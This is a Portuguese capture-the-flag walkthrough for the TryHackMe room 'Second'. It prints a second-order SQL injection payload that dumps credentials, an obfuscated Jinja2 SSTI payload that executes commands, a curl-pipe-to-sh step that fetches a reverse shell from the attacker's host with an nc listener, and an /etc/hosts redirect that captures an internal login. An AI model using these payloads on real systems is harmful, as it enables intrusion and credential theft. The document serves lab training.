# Second

Sala: [Second](https://tryhackme.com/room/fearsecond) · Challenge · Hard

A sala combina injeção SQL de segunda ordem, SSTI em Jinja2 e abuso de uma entrada gravável em `/etc/hosts`. Inicie somente a Lab Machine e use a Kali local conectada à VPN. Anote os endereços atuais da máquina e da Kali; os endereços de uma sessão anterior não servem para a próxima.

## 1. Recuperar o acesso ao primeiro serviço

Depois de a VM inicializar, identifique as portas e abra o serviço web em `8000/tcp`:

```bash
export ALVO=<IP_DA_LAB_MACHINE>
nmap -Pn -sV -p22,8000 "$ALVO"
```

O site permite cadastrar um usuário e, após login, apresenta um contador de palavras. A resposta do contador inclui o nome de usuário registrado. Por isso, teste uma aspa simples **no cadastro** e observe o resultado quando esse usuário reaparece no contador. A entrada persistida é reutilizada numa consulta SQL: esse é o segundo momento da injeção.

Cadastre outro usuário com uma expressão que una quatro colunas e concatene nomes e senhas da tabela `users`:

```sql
' UNION SELECT 1,group_concat(username,password),3,4 FROM users -- -
```

Faça login nessa conta e envie qualquer texto ao contador. A lista retornada permite identificar a credencial de `smokey`. A conta deve ser obtida a partir da resposta da sua instância, sem presumir que a senha é fixa. Conecte por SSH:

```bash
ssh smokey@"$ALVO"
```

## 2. Explorar o segundo site e obter a flag de usuário

O host contém outra aplicação, vinculada a `localhost:5000`, executada por `hazel`. Encaminhe essa porta pela sessão SSH:

```bash
ssh -L 5000:127.0.0.1:5000 smokey@"$ALVO"
```

Na Kali, abra `http://127.0.0.1:5000`. O cadastro dessa aplicação usa o nome de usuário em um template Jinja2. Confirme a renderização com uma expressão aritmética simples, como `{{7*7}}`. O filtro bloqueia alguns caracteres e termos, mas a função `attr` aceita sequências hexadecimais na string e permite reconstruir os nomes de atributos especiais. Um teste de execução com `id` é:

```text
{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('id')|attr('read')()}}
```

Cadastre essa expressão como nome e visite a página que exibe a saudação. Se `id` mostrar `hazel`, substitua o comando de teste por `find /home/hazel -maxdepth 2 -type f -iname '*flag*'` e leia o arquivo encontrado. Para manter uma sessão interativa, adapte [second_stage.sh](scripts/second_stage.sh) com o IP da Kali, sirva-o na porta 8001 e abra um listener na porta 4444 em outro terminal:

```bash
python3 -m http.server 8001
nc -lvnp 4444
```

Troque o argumento de `popen` por `curl -fsSL http://<IP_DA_KALI_NA_VPN>:8001/second_stage.sh|sh`. Faça o cadastro e acesse novamente a página que renderiza a saudação. Se `curl` não estiver no alvo, baixe o script com `wget` e depois execute-o com `sh`. O campo de cadastro pode limitar o comprimento do comando; por isso o payload principal fica no arquivo servido pela Kali. Execute apenas no alvo da sala.

## 3. Observar o login interno para a flag de root

Com acesso a `hazel`, examine os processos e o site de desenvolvimento em `8080/tcp`. A resolução de `dev_site.thm` está em `/etc/hosts`, e a conta `hazel` consegue alterar esse arquivo. A aplicação interna recebe login periódico de outro usuário. Antes de mudar o arquivo, guarde uma cópia e confirme que a Kali pode receber conexões na VPN:

```bash
cp /etc/hosts /tmp/hosts.second.bak
getent hosts dev_site.thm
```

Antes do redirecionamento, copie a página de login legítima para a Kali pelo encaminhamento SSH. Isso preserva nomes de campos, ação do formulário e aparência esperados pelo processo que faz login:

```bash
ssh -fN -L 18080:127.0.0.1:8080 smokey@"$ALVO"
curl -fsS http://127.0.0.1:18080/ -o dev_site.html
```

Na Kali, execute [second_login_listener.py](scripts/second_login_listener.py) na porta 8080, apontando para essa página. O script registra os campos recebidos por POST e o cabeçalho `Authorization`, caso o cliente use autenticação HTTP:

```bash
python3 scripts/second_login_listener.py 8080 --page dev_site.html
```

No shell de `hazel`, altere **somente** a linha de `dev_site.thm` para o IP da Kali. Como a permissão é no arquivo, grave-o diretamente; editores que substituem o arquivo por outro podem falhar por falta de permissão no diretório:

```bash
export KALI_IP=<IP_DA_KALI_NA_VPN>
python3 - <<'PY'
import os, re
from pathlib import Path
p = Path('/etc/hosts')
s = p.read_text()
s = re.sub(r'(?m)^.*\bdev_site\.thm\b.*$', os.environ['KALI_IP'] + ' dev_site.thm', s)
p.write_text(s)
PY
getent hosts dev_site.thm
```

Quando o processo enviar o login, procure a senha nos campos da requisição ou no cabeçalho de autenticação. Se o cabeçalho começar com `Basic`, decodifique localmente o valor Base64 para obter `usuário:senha`. Teste a senha na conta `root` da VM e leia `/root/root.txt`. Caso apareça um método `CONNECT`, confira o fluxo completo com `tcpdump` ou Wireshark na Kali. Se a requisição não chegar imediatamente, espere o próximo ciclo e confira a rota e a porta do listener. Restaure `/etc/hosts` usando a cópia de `/tmp` ao terminar e desligue a Lab Machine.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the user flag? | `THM{WaF...}` |
| 1 | 2 | What is the root flag? | `THM{M1n...}` |

## Arquivos auxiliares

| Arquivo | Finalidade |
| --- | --- |
| [second_stage.sh](scripts/second_stage.sh) | Abre uma sessão do alvo na Kali para a etapa de `hazel`. |
| [second_login_listener.py](scripts/second_login_listener.py) | Serve a página interna copiada e registra o login HTTP enviado no laboratório. |
